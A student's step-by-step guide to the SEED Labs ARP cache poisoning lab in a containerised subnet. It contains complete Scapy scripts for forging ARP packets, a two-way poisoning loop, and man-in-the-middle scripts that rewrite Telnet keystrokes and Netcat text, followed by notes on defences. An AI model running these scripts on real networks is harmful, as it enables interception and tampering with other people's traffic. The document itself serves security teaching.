# SEED Labs: ARP Cache Poisoning Attack Lab Guide

## Interactive Mission & Step-by-Step Technical Guide

**Course Reference:** Computer & Internet Security / Network Security (SEED Labs)
**Lab Manual Reference:** [Web_ARP_Attack.pdf](file:///C:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/lab/manuals/Web_ARP_Attack.pdf)
**Target Environment:** SEED Ubuntu 20.04 VM (credentials: `seed` / `dees`)
**VM Working Directory:** `~/Downloads/Labsetup_ARP/` (or `~/Downloads/Labsetup/`)
**Shared Code Volume:** `./volumes` on VM <-> `/volumes` inside container `hostM`
**Network Topology:** Subnet `10.9.0.0/24`: Host A (`10.9.0.5`), Host B (`10.9.0.6`), Host M (`10.9.0.105`)

---

## 1. Lab Execution Progress & Navigation

| Task                    | Topic                         | Key Objective & Tool                                                                | Status             |
| :---------------------- | :---------------------------- | :---------------------------------------------------------------------------------- | :----------------- |
| **Section 2**     | Container Setup & Topology    | Bring up Docker containers & test bridge connectivity                               | [PASSED] Verified  |
| **Task 1.A**      | ARP Request Poisoning         | Forged ARP request (`op=1`) mapping B's IP to M's MAC                             | [PASSED] Verified  |
| **Task 1.B**      | ARP Reply Poisoning           | Unsolicited reply (`op=2`) tested on existing vs absent cache entries             | [PASSED] Verified  |
| **Task 1.C**      | Gratuitous ARP Poisoning      | Gratuitous broadcast tested on existing vs absent cache entries                     | [PASSED] Verified  |
| **Task 2 Step 1** | Continuous Dual Poisoning     | Background poisoning loop locking A & B onto M's MAC                                | [PASSED] Verified  |
| **Task 2 Step 2** | Testing with `ip_forward=0` | Verify packet blackholing (100% loss) without routing                               | [PASSED] Verified  |
| **Task 2 Step 3** | Testing with `ip_forward=1` | Verify routing through M with TTL decrement (`ttl=63`)                            | [PASSED] Verified  |
| **Task 2 Step 4** | MITM on Telnet                | Sniff-and-spoof keystroke modification (`'s' -> 'Z'`) with loop prevention filter | [PASSED] Verified  |
| **Task 3**        | MITM on Netcat                | Real-name byte-for-byte replacement preserving TCP sequence numbers                 | [CURRENT BOOKMARK] |
| **Section 6**     | Lab Report Deliverables       | Verification screenshots, terminal logs, and code analysis                          | [READY]            |

---

## 2. Core Concept: How ARP Works (Read First)

> [!IMPORTANT]
> Understanding *why* ARP is vulnerable is the foundation for every task in this lab. Read this before running any commands.

### What is ARP?

ARP (Address Resolution Protocol) bridges Layer 2 (Ethernet/MAC) and Layer 3 (IP). Every device on a local area network (LAN) must resolve an IP address to a physical MAC address before encapsulating and transmitting an Ethernet frame.

```text
IP Layer (Layer 3)      -- Knows destination IP (e.g. 10.9.0.6)
       |
       | "Who has 10.9.0.6? Tell 10.9.0.5"  <-- ARP Request (broadcast)
       v
Ethernet (Layer 2)      -- Needs destination MAC to construct frame header
```

The resolved mapping is cached in kernel memory (the ARP cache) to avoid repeating resolution for every individual packet.

### ARP Packet Fields (Exam-Critical)

| Field     | Meaning                               | Attack Role                                         |
| :-------- | :------------------------------------ | :-------------------------------------------------- |
| `op=1`  | ARP Request -- "Who has IP X? Tell Y" | Spoofable: Attacker sets arbitrary `psrc`         |
| `op=2`  | ARP Reply -- "IP X is at MAC Y"       | Spoofable: Transmitted unsolicited                  |
| `psrc`  | Sender protocol address (IP)          | Forged by attacker to impersonate a victim host     |
| `hwsrc` | Sender hardware address (MAC)         | Set to attacker's MAC to intercept traffic          |
| `pdst`  | Target protocol address (IP)          | Intended target IP address                          |
| `hwdst` | Target hardware address (MAC)         | Unicast destination MAC (or broadcast for requests) |

### Why ARP Has No Authentication

ARP was designed in 1982 (RFC 826) under the premise of a trusted local network. It has three fundamental design flaws:

1. **Stateless Protocol:** Hosts accept replies even without issuing a prior request.
2. **Zero Authentication:** No digital signature, cryptographic verification, or authorization checks exist.
3. **Optimistic Cache Update:** Operating system kernels update their ARP cache upon receiving ARP packets without cross-verifying identity.

### Network Topology Diagram

```text
                        [ Subnet: 10.9.0.0/24 ]

    +-----------------------+               +-----------------------+
    |    Host A (Alice)     |               |     Host B (Bob)      |
    |       10.9.0.5        |               |       10.9.0.6        |
    | MAC: 02:42:0a:09:00:05|               | MAC: 02:42:0a:09:00:06|
    +-----------+-----------+               +-----------+-----------+
                |                                       |
                +-------------------+-------------------+
                                    | (Docker Bridge: br-xxxxxxxx)
                        +-----------+-----------+
                        |   Host M (Mallory)    |
                        |      10.9.0.105       |
                        | MAC: 02:42:0a:09:00:69|
                        +-----------------------+
```

Attacker Goal: Deceive Host A into believing Host B is at M's MAC, and deceive Host B into believing Host A is at M's MAC. This places Host M completely in the middle.

---

## 3. The Operational Story: Operation "Ghost in the Wire"

### Scenario & Threat Model

You are investigating an internal security breach at Apex Global Finance. All systems operate inside the `10.9.0.0/24` subnet. High-end perimeter firewalls guard the exterior, but an unauthorized rogue terminal (Host M) has connected directly to a physical wall jack in the conference room.

- **Host A (`10.9.0.5` - Alice):** Financial analyst workstation initiating terminal sessions.
- **Host B (`10.9.0.6` - Bob):** Core banking and accounting server.
- **Host M (`10.9.0.105` - Mallory):** Rogue machine executing Layer-2 poisoning attacks.

### Tactical Phases

1. **Phase 1 (Cache Poisoning Fundamentals):** Test ARP Requests, ARP Replies, and Gratuitous ARP to map out operating system cache acceptance rules.
2. **Phase 2 (Dual Poisoning & Routing Control):** Continuously poison both endpoints to control traffic flow; contrast packet dropping (`ip_forward=0`) with transparent forwarding (`ip_forward=1`).
3. **Phase 3 (Live Keystroke Substitution):** Infiltrate an unencrypted Telnet connection and rewrite interactive keystrokes on-the-fly (`'s' -> 'Z'`).
4. **Phase 4 (Byte-Stream Integrity & Netcat):** Intercept a live Netcat TCP transmission and substitute a targeted string while maintaining exact byte length to prevent TCP sequence number desynchronization.

---

## 4. Quick Copy Command Cheatsheet

> [!TIP]
> Default SEED VM Credentials: Username `seed`, Password `dees`.Built-in SEED VM Docker aliases:
>
> - `dcbuild` = `docker compose build`
> - `dcup` = `docker compose up`
> - `dcdown` = `docker compose down`
> - `dockps` = `docker ps --format "{{.ID}} {{.Names}}"`
> - `docksh <id>` = `docker exec -it <id> /bin/bash`

---

## 5. Environment Setup Using Containers (Section 2)

### Step 1: Starting the Containerized Topology

Navigate to the setup directory and start the three containers:

```bash
# 1. Navigate to lab setup directory
cd ~/Downloads/Labsetup

# 2. Build and launch containers in detached mode
dcbuild
dcup -d

# 3. List active containers to obtain container IDs
dockps
```

#### Command & Flag Breakdown:

- `cd ~/Downloads/Labsetup`: Moves into the directory containing `docker-compose.yml` and the `volumes/` directory.
- `dcbuild`: Rebuilds container images from local Dockerfiles if modified.
- `dcup -d`: Starts all containers in detached mode (`-d`), running them in the background.
- `dockps`: Prints running container IDs and names for quick reference.

#### Expected Output:

```text
a4f91e809312 hostA-10.9.0.5
58c2b7194ab0 hostB-10.9.0.6
e70d47ac1891 hostM-10.9.0.105
```

---

### Step 2: Verifying Network Interfaces and Volume Mounts

The attacker container `hostM` mounts `./volumes` from the SEED VM host into `/volumes` inside the container. This allows you to write Python scripts directly in the VM using your preferred text editor while running them inside `hostM`.

```bash
# Verify the Docker bridge network on the SEED VM host
ip address | grep -E "br-|10.9.0\."
```

#### Expected Output:

```text
6: br-5d7fa2818a09: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 ...
    inet 10.9.0.1/24 brd 10.9.0.255 scope global br-5d7fa2818a09
```

---

## 6. Task 1: ARP Cache Poisoning

### Task 1.A: ARP Cache Poisoning Using ARP Request

> **Objective:** Send a spoofed ARP Request from Host M to Host A, claiming that Host B (`10.9.0.6`) has Host M's MAC address (`02:42:0a:09:00:69`).

#### Concept: Why ARP Requests Can Poison Caches

When Host A receives an ARP Request, the Linux kernel extracts the sender's IP (`psrc`) and MAC (`hwsrc`) from the payload and updates its local ARP cache. The kernel assumes that because the sender communicated with it, caching the mapping now saves a future ARP resolution broadcast. The attacker exploits this behavior by forging `psrc=10.9.0.6` and `hwsrc=02:42:0a:09:00:69`.

#### Step 1: Create the Python Attack Script (`task1a_request.py`)

Execute the following command on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/task1a_request.py
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

# Construct Layer-2 Ethernet Frame and Layer-3 ARP Request
ether = Ether(src=MAC_M, dst=MAC_A)
arp = ARP(
    op=1,                       # 1 = ARP Request
    psrc=IP_B,                  # Spoofed sender IP (claims to be Host B)
    hwsrc=MAC_M,                # Attacker MAC (Host M)
    pdst=IP_A,                  # Target IP (Host A, recipient)
    hwdst="00:00:00:00:00:00"   # Unknown target MAC in requests
)

pkt = ether / arp
print("[*] Sending spoofed ARP Request to Host A...")
sendp(pkt, iface="eth0")       # sendp operates at Layer 2
EOF
chmod +x volumes/task1a_request.py
```

#### Command & Flag Breakdown:

- `cat << 'EOF' > volumes/task1a_request.py`: Writes the multi-line script directly into the shared `volumes/` directory on the VM host without manual editor intervention. Quoting `'EOF'` prevents shell variable substitution.
- `chmod +x volumes/task1a_request.py`: Grants execution permissions to the script.
- `Ether(src=MAC_M, dst=MAC_A)`: Directs the Ethernet frame directly to Host A as a unicast frame.
- `op=1`: Sets the ARP operation code to Request.
- `psrc=IP_B`: Sets the claimed protocol address to Host B (`10.9.0.6`).
- `hwsrc=MAC_M`: Sets the claimed hardware address to Host M (`02:42:0a:09:00:69`).
- `pdst=IP_A`: Sets the target IP address to Host A (`10.9.0.5`).
- `sendp(pkt, iface="eth0")`: Sends raw packets at Layer 2 using the specified network interface.

[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ cat << 'EOF' > volumes/task1a_request.py

> #!/usr/bin/env python3
> from scapy.all import *
>
> IP_A = "10.9.0.5"
> MAC_A = "02:42:0a:09:00:05"
>
> IP_B = "10.9.0.6"
> MAC_M = "02:42:0a:09:00:69"
>
> # Construct Layer-2 Ethernet Frame and Layer-3 ARP Request
>
> ether = Ether(src=MAC_M, dst=MAC_A)
> arp = ARP(
> op=1,                       # 1 = ARP Request
> psrc=IP_B,                  # Spoofed sender IP (claims to be Host B)
> hwsrc=MAC_M,                # Attacker MAC (Host M)
> pdst=IP_A,                  # Target IP (Host A, recipient)
> hwdst="00:00:00:00:00:00"   # Unknown target MAC in requests
> )
>
> pkt = ether / arp
> print("[*] Sending spoofed ARP Request to Host A...")
> sendp(pkt, iface="eth0")       # sendp operates at Layer 2
> EOF
> [11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ chmod +x volumes/task1a_request.py
> [11/28/26]seed@VM:~/.../Labsetup_APP_Cache$

#### Step 2: Execution & Verification

Run across two separate terminal sessions:

```bash
# [Terminal 1 - Host A]: Check initial ARP cache
docksh <hostA_id>
arp -n

# [Terminal 2 - Host M]: Execute spoofing script
docksh <hostM_id>
python3 /volumes/task1a_request.py

# [Terminal 1 - Host A]: Inspect updated ARP cache
arp -n
```

#### Expected Output on Host A:

```text
Address          HWtype  HWaddress           Flags Mask            Iface
10.9.0.6         ether   02:42:0a:09:00:69   C                     eth0
```

#### Result & Verification Analysis:

[PASSED] Successful. Host A registers the mapping. `Flags=C` indicates a Complete, dynamically resolved entry. Host A will now address all Ethernet frames meant for Host B directly to Host M's hardware interface.

---

### Task 1.B: ARP Cache Poisoning Using ARP Reply

> **Objective:** Test unsolicited ARP replies (`op=2`) under two distinct conditions:
>
> - **Scenario 1:** B's IP is already present in A's ARP cache.
> - **Scenario 2:** B's IP is NOT present in A's ARP cache (flushed with `arp -d`).

#### Concept: Why Replies Behave Differently

An ARP Reply (`op=2`) is strictly intended as a direct response to a previously broadcast request. If a host receives an unsolicited reply for an IP already in its cache, Linux updates the entry to keep its records current. However, if the IP does not exist in the cache, modern Linux kernels drop unsolicited replies to prevent blind cache stuffing.

#### Step 1: Create the Python Attack Script (`task1b_reply.py`)

Execute on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/task1b_reply.py
#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

ether = Ether(src=MAC_M, dst=MAC_A)
arp = ARP(
    op=2,                       # 2 = ARP Reply
    psrc=IP_B,                  # Spoofed IP (claims to be Host B)
    hwsrc=MAC_M,                # Attacker MAC (Host M)
    pdst=IP_A,                  # Target IP (Host A)
    hwdst=MAC_A                 # Target MAC (Host A)
)

pkt = ether / arp
print("[*] Sending spoofed ARP Reply to Host A...")
sendp(pkt, iface="eth0")
EOF
chmod +x volumes/task1b_reply.py
```

#### Command & Flag Breakdown:

- `cat << 'EOF' > volumes/task1b_reply.py`: Writes the script into the `volumes/` directory.
- `chmod +x volumes/task1b_reply.py`: Makes the script executable.
- `op=2`: Specifies an ARP Reply packet instead of a Request.
- `hwdst=MAC_A`: Supplies Host A's known MAC address because replies are addressed directly to the requester.

#### Step 2: Execution: Scenario 1 (Cache Entry Already Exists)

```bash
# 1. On Host A: Ping Host B once to generate a legitimate cache entry
ping -c 1 10.9.0.6
arp -n

# 2. On Host M: Send the spoofed reply
python3 /volumes/task1b_reply.py

# 3. On Host A: Verify if cache was updated
arp -n
```

#### Expected Output (Scenario 1):

```text
Address          HWtype  HWaddress           Flags Mask            Iface
10.9.0.6         ether   02:42:0a:09:00:69   C                     eth0
```

[PASSED] Successful. The legitimate entry for `10.9.0.6` was overwritten with Host M's MAC address.

#### Step 3: Execution: Scenario 2 (Cache Entry Does Not Exist)

```bash
# 1. On Host A: Delete the cache entry for Host B
arp -d 10.9.0.6
arp -n

# 2. On Host M: Send the spoofed reply again
python3 /volumes/task1b_reply.py

# 3. On Host A: Check if entry was created
arp -n
```

#### Expected Output (Scenario 2):

```text
Address          HWtype  HWaddress           Flags Mask            Iface
# (Entry for 10.9.0.6 is completely absent)
```

[FAILED] Dropped by Kernel. The Linux kernel discards unsolicited ARP replies for addresses not already tracked in the local cache.

---

### Task 1.C: ARP Cache Poisoning Using Gratuitous ARP Message

> **Objective:** Broadcast a Gratuitous ARP packet where `psrc == pdst == 10.9.0.6`, testing both Scenario 1 (entry in cache) and Scenario 2 (entry absent).

#### Concept: What is Gratuitous ARP?

A Gratuitous ARP is an ARP announcement packet broadcast by a host to declare or update its own IP-to-MAC mapping across the entire subnet (`psrc == pdst`). Legitimate use cases include IP conflict detection and high-availability cluster failovers. Attackers use it to poison all hosts on the broadcast domain simultaneously.

#### Step 1: Create the Python Attack Script (`task1c_gratuitous.py`)

Execute on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/task1c_gratuitous.py
#!/usr/bin/env python3
from scapy.all import *

IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

ether = Ether(src=MAC_M, dst="ff:ff:ff:ff:ff:ff")  # Ethernet Broadcast
arp = ARP(
    op=1,                         # ARP Request (or op=2 for reply announcement)
    psrc=IP_B,                    # Sender IP = Host B
    pdst=IP_B,                    # Destination IP = Host B (psrc == pdst)
    hwsrc=MAC_M,                  # Sender MAC = Host M (spoofed mapping)
    hwdst="ff:ff:ff:ff:ff:ff"    # Broadcast target MAC
)

pkt = ether / arp
print("[*] Broadcasting Gratuitous ARP packet for 10.9.0.6...")
sendp(pkt, iface="eth0")
EOF
chmod +x volumes/task1c_gratuitous.py
```

#### Command & Flag Breakdown:

- `dst="ff:ff:ff:ff:ff:ff"`: Broadcasts the frame to every host connected to the local switch/bridge.
- `psrc=IP_B` and `pdst=IP_B`: Sets sender and target IP to the same value, matching the Gratuitous ARP standard signature.

#### Step 2: Execution & Verification

```bash
# Scenario 1: Entry exists in cache
# On Host A:
ping -c 1 10.9.0.6
# On Host M:
python3 /volumes/task1c_gratuitous.py
# On Host A:
arp -n
# Result: 10.9.0.6 mapped to 02:42:0a:09:00:69 ([PASSED])

# Scenario 2: Entry deleted from cache
# On Host A:
arp -d 10.9.0.6
# On Host M:
python3 /volumes/task1c_gratuitous.py
# On Host A:
arp -n
# Result: Entry is absent ([FAILED])
```

---

## 7. Task 2: MITM Attack on Telnet using ARP Cache Poisoning

### Concept: What Makes a Complete MITM

To execute a true Man-in-the-Middle attack, traffic in **both directions** must traverse the attacker:

- Poison Host A: Map `10.9.0.6` -> Host M's MAC.
- Poison Host B: Map `10.9.0.5` -> Host M's MAC.

Furthermore, Linux ARP cache entries naturally expire or refresh upon normal communication. A continuous daemon is required to maintain the poisoned state.

---

### Step 1: Continuous Dual Poisoning Daemon

#### Create the Python Attack Script (`mitm_poison.py`)

Execute on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/mitm_poison.py
#!/usr/bin/env python3
import time
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"

MAC_M = "02:42:0a:09:00:69"

# Packet 1: Tell Host A that B is at Host M
pkt_A = Ether(src=MAC_M, dst=MAC_A) / ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
# Packet 2: Tell Host B that A is at Host M
pkt_B = Ether(src=MAC_M, dst=MAC_B) / ARP(op=2, psrc=IP_A, hwsrc=MAC_M, pdst=IP_B, hwdst=MAC_B)

print("[*] Starting dual ARP cache poisoning daemon (5-second loop)...")
try:
    while True:
        sendp(pkt_A, iface="eth0", verbose=False)
        sendp(pkt_B, iface="eth0", verbose=False)
        time.sleep(5)
except KeyboardInterrupt:
    print("\n[*] Poisoning daemon stopped.")
EOF
chmod +x volumes/mitm_poison.py
```

#### Command & Flag Breakdown:

- `cat << 'EOF' > volumes/mitm_poison.py`: Writes the dual poison daemon script into the shared `volumes/` directory.
- `chmod +x volumes/mitm_poison.py`: Marks the daemon as executable.
- `while True ... time.sleep(5)`: Sends poisoned ARP replies every 5 seconds to prevent cache timeout and legitimate refresh.

#### Execution on Host M:

```bash
# Inside container hostM, start the poisoning script in the background
docksh <hostM_id>
python3 /volumes/mitm_poison.py &
```

> [!TIP]
> The trailing `&` operator runs the process in the background. Use `jobs` to list active jobs and `kill %1` to terminate job number 1 when finished.

---

### Step 2: Testing with IP Forwarding Disabled (`ip_forward=0`)

When a Linux host receives an IP packet addressed to another IP address, its behavior is governed by the `net.ipv4.ip_forward` kernel setting. If set to `0`, the packet is dropped immediately.

```bash
# On Host M: Disable kernel IP forwarding
sysctl net.ipv4.ip_forward=0

# On Host A: Attempt to ping Host B
ping -c 4 10.9.0.6
```

#### Expected Output on Host A:

```text
PING 10.9.0.6 (10.9.0.6) 56(84) bytes of data.
--- 10.9.0.6 ping statistics ---
4 packets transmitted, 0 received, 100% packet loss, time 3072ms
```

#### Analysis:

Host A addresses frames to Host M's MAC address. Host M inspects the packet, notices destination IP `10.9.0.6` is not local, and drops it. Host M acts as an accidental **black hole**.

---

### Step 3: Testing with IP Forwarding Enabled (`ip_forward=1`)

```bash
# On Host M: Enable kernel IP forwarding
sysctl net.ipv4.ip_forward=1

# On Host A: Ping Host B again
ping -c 4 10.9.0.6
```

#### Expected Output on Host A:

```text
64 bytes from 10.9.0.6: icmp_seq=1 ttl=63 time=0.812 ms
64 bytes from 10.9.0.6: icmp_seq=2 ttl=63 time=0.795 ms
```

#### Analysis:

The ping succeeds, but examine the Time-To-Live field: `ttl=63`. Under Linux, direct communication within a single subnet yields `ttl=64`. Because the packet was routed through Host M, the IP TTL field was decremented by 1, providing mathematical proof that Host M is actively routing traffic between A and B.

---

### Step 4: Live MITM Telnet Keystroke Tampering

#### Concept: Keystroke Interception & Loop Prevention

Telnet transmits data character-by-character as interactive keystrokes without line buffering. In this step, Host M intercepts keystrokes typed by Alice on Host A, replaces any alphanumeric character with `'Z'`, and forwards the modified packet to Host B.

**Preventing the Packet Storm Loop:**
When Host M transmits a spoofed packet via `send()`, that packet appears on interface `eth0`. If Host M's sniffer captures its own transmitted packet, it will enter an infinite re-injection loop. We enforce a Berkeley Packet Filter (BPF): `tcp and (ether src MAC_A or ether src MAC_B)` so Scapy only captures frames originating from A or B, never from M.

#### Step 1: Create the Python Attack Script (`mitm_telnet.py`)

Execute on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/mitm_telnet.py
#!/usr/bin/env python3
import re
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"

def spoof_pkt(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return

    # Client (Host A) -> Server (Host B): Modify keystrokes
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].payload)
        del(newpkt[TCP].chksum)

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load
            try:
                text = data.decode('latin1')
                newtext = re.sub(r'[a-zA-Z0-9]', 'Z', text)
                newdata = newtext.encode('latin1')
            except Exception:
                newdata = b'Z' * len(data)

            print(f"[A -> B] Tampered: {data} -> {newdata}")
            send(newpkt/newdata, verbose=False)
        else:
            send(newpkt, verbose=False)

    # Server (Host B) -> Client (Host A): Forward echo response untouched
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].chksum)
        send(newpkt, verbose=False)

# BPF Filter to prevent sniffing Host M's own re-injected frames
f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
print(f"[*] Sniffing Telnet traffic on eth0 with filter: {f}")
sniff(iface='eth0', filter=f, prn=spoof_pkt)
EOF
chmod +x volumes/mitm_telnet.py
```

#### Command & Flag Breakdown:

- `cat << 'EOF' > volumes/mitm_telnet.py`: Writes the Telnet keystroke modification script.
- `del(newpkt.chksum)` / `del(newpkt[TCP].chksum)`: Clears existing checksums so Scapy recalculates valid checksums automatically upon transmission.
- `f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"`: Restricts BPF capture to frames sourced from A or B, completely avoiding the infinite loop packet storm.

#### Step 2: Execution Sequence

```bash
# 1. Ensure mitm_poison.py is actively running in background on Host M

# 2. On Host M: Temporarily enable IP forwarding so initial Telnet handshake connects
sysctl net.ipv4.ip_forward=1

# 3. On Host A: Establish Telnet connection to Host B
telnet 10.9.0.6
# Log in with username 'seed' and password 'dees'

# 4. Once logged in, on Host M: Disable kernel forwarding and launch mitm_telnet.py
sysctl net.ipv4.ip_forward=0
python3 /volumes/mitm_telnet.py

# 5. On Host A: Type commands into the Telnet shell (e.g., ls, pwd, cat)
```

#### Expected Terminal Output on Host A:

```text
seed@hostB:~$ ZZZZZ
```

Every character typed by the user is substituted with `Z` before arriving at Server B. Server B echoes `Z` back to Alice's terminal.

---

## 8. Task 3: MITM Attack on Netcat using ARP Cache Poisoning

> **Objective:** Intercept a Netcat TCP data stream and substitute a personal name with an equal-length sequence of characters (e.g., replacing `'Shalin'` with `'AAAAAA'`) to preserve TCP sequence numbers.

### Concept: Why Length Preservation is Mandatory

TCP is a byte-stream connection governed by sequence and acknowledgment numbers. If an interceptor modifies payload length without rewriting and tracking all subsequent TCP sequence and acknowledgment numbers in both directions, the TCP state machine desynchronizes, resulting in retransmission storms and connection resets. By performing an exact byte-for-byte replacement, TCP sequence numbers remain perfectly synchronized.

#### Step 1: Create the Python Attack Script (`mitm_nc.py`)

Execute on the SEED VM terminal inside `~/Downloads/Labsetup`:

```bash
cat << 'EOF' > volumes/mitm_nc.py
#!/usr/bin/env python3
import re
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"

IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"

# Name configuration (Ensure replacement matches target length exactly)
TARGET_NAME = "Shalin"
REPLACEMENT = "A" * len(TARGET_NAME)  # 6 characters -> 6 'A's

print(f"[*] Targeting '{TARGET_NAME}' ({len(TARGET_NAME)} bytes) -> '{REPLACEMENT}'")

def spoof_pkt(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return

    # Client (Host A) -> Server (Host B): Substitute target name
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].payload)
        del(newpkt[TCP].chksum)

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load
            try:
                text = data.decode('utf-8', errors='ignore')
                if re.search(re.escape(TARGET_NAME), text, re.IGNORECASE):
                    newtext = re.sub(re.escape(TARGET_NAME), REPLACEMENT, text, flags=re.IGNORECASE)
                    newdata = newtext.encode('utf-8')
                    print(f"\n[!] Replaced: {text.strip()} -> {newtext.strip()}")
                else:
                    newdata = data
            except Exception:
                newdata = data
            send(newpkt/newdata, verbose=False)
        else:
            send(newpkt, verbose=False)

    # Server (Host B) -> Client (Host A): Forward server messages untouched
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        newpkt = IP(bytes(pkt[IP]))
        del(newpkt.chksum)
        del(newpkt[TCP].chksum)
        send(newpkt, verbose=False)

f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
sniff(iface='eth0', filter=f, prn=spoof_pkt)
EOF
chmod +x volumes/mitm_nc.py
```

#### Command & Flag Breakdown:

- `cat << 'EOF' > volumes/mitm_nc.py`: Writes the Netcat stream interceptor script.
- `TARGET_NAME = "Shalin"` / `REPLACEMENT = "A" * len(TARGET_NAME)`: Ensures the substituted string has exactly identical byte length, avoiding TCP sequence number drift.

#### Step 2: Execution Sequence

```bash
# 1. On Host B (Server): Start Netcat listening on TCP port 9090
nc -lp 9090

# 2. On Host A (Client): Connect to Host B on port 9090
nc 10.9.0.6 9090

# 3. On Host M: Set forwarding to 0 and run the Netcat MITM interceptor
sysctl net.ipv4.ip_forward=0
python3 /volumes/mitm_nc.py

# 4. On Host A: Type messages containing the targeted name:
# Hello Shalin
# Author: Shalin
```

#### Expected Output:

- **Host A Terminal:** Types `Hello Shalin`
- **Host B Terminal:** Receives `Hello AAAAAA`
- **Host M Terminal:** Logs `[!] Replaced: Hello Shalin -> Hello AAAAAA`

---

## 9. Lab Learning Summary (Exam Quick Reference)

### ARP Attack Outcomes Matrix

| Attack Type                      | Existing Cache Entry? | Result                  | Kernel Reason                                                    |
| :------------------------------- | :-------------------- | :---------------------- | :--------------------------------------------------------------- |
| **ARP Request (`op=1`)** | Either (Yes or No)    | [PASSED] Cache Updated  | Kernel optimistically caches sender IP/MAC on incoming requests  |
| **ARP Reply (`op=2`)**   | Yes                   | [PASSED] Cache Updated  | Kernel accepts replies for IP addresses already in cache         |
| **ARP Reply (`op=2`)**   | No                    | [FAILED] Packet Dropped | Kernel discards unsolicited replies if no pending request exists |
| **Gratuitous ARP**         | Yes                   | [PASSED] Cache Updated  | Updates existing cache entry across broadcast domain             |
| **Gratuitous ARP**         | No                    | [FAILED] Packet Dropped | Discarded under same logic as unsolicited replies                |

### Key Command Reference

| Command                          | Purpose                                               |
| :------------------------------- | :---------------------------------------------------- |
| `arp -n`                       | Display kernel ARP cache in numerical format (no DNS) |
| `arp -d <IP>`                  | Flush / delete specific entry from ARP cache          |
| `ping -c N <IP>`               | Transmit N ICMP Echo requests (seeds ARP entry)       |
| `sysctl net.ipv4.ip_forward=1` | Enable kernel IP routing (transparent MITM)           |
| `sysctl net.ipv4.ip_forward=0` | Disable kernel IP routing (packet blackholing)        |
| `nc -lp <port>`                | Netcat: Listen on specified TCP port                  |
| `nc <ip> <port>`               | Netcat: Connect to remote host and port               |
| `telnet <ip>`                  | Telnet interactive terminal client                    |
| `docksh <id>`                  | Open interactive root bash shell inside container     |
| `python3 /volumes/<script>`    | Execute attack script from bind-mounted directory     |

### Why This Attack Succeeds (Exam Theoretical Framework)

1. **Unauthenticated Protocol:** ARP frames lack cryptographic identity proof.
2. **Stateless Nature:** Operating systems process ARP replies without requiring a recorded outgoing query.
3. **Optimistic Caching:** Kernels record mapping data from incoming requests to optimize network overhead.
4. **Separation of Layers:** IP routing and TCP connections assume Layer-2 delivery is faithful.

### Defenses Against ARP Poisoning

| Defense                                | Mechanism                                                        | Limitations                                            |
| :------------------------------------- | :--------------------------------------------------------------- | :----------------------------------------------------- |
| **Dynamic ARP Inspection (DAI)** | Network switches snoop DHCP bindings and drop forged ARP packets | Requires enterprise managed switches                   |
| **Static ARP Entries**           | Hardcoding MAC addresses (`arp -s <ip> <mac>`)                 | Impractical to maintain across large networks          |
| **Monitoring Tools**             | Daemons such as `arpwatch` alert on MAC changes                | Detection only; does not block attack in real time     |
| **Encrypted Protocols**          | TLS/HTTPS and SSH protect payload confidentiality                | Attack can still intercept; cannot read or tamper data |
| **VLAN Segmentation**            | Separates broadcast domains into isolated segments               | Confines ARP poisoning to the local VLAN               |

---

## 10. Lab Report Deliverables Checklist

- [ ] Task 1.A: Screenshots of Host A ARP table before and after spoofed request.
- [ ] Task 1.B: Screenshots of Scenario 1 (cache updated) vs Scenario 2 (reply ignored).
- [ ] Task 1.C: Screenshots of Gratuitous ARP results under both scenarios.
- [ ] Task 2 Steps 2 & 3: Ping packet loss comparison (`ip_forward=0` vs `ttl=63` with `ip_forward=1`).
- [ ] Task 2 Step 4: Telnet session terminal capture showing `'s' -> 'Z'` modification.
- [ ] Task 3: Netcat terminal capture showing byte-for-byte name substitution.
- [ ] Technical explanations of checksum recalculation and BPF filter loop prevention.

root@e9bfb83cc26b:/# exit
exit
[11/28/26]seed@VM:~/.../Labsetup_APP_Cache$ cat << 'EOF' > volumes/task1b_reply.py

> #!/usr/bin/env python3
> from scapy.all import *
>
> IP_A = "10.9.0.5"
> MAC_A = "02:42:0a:09:00:05"
>
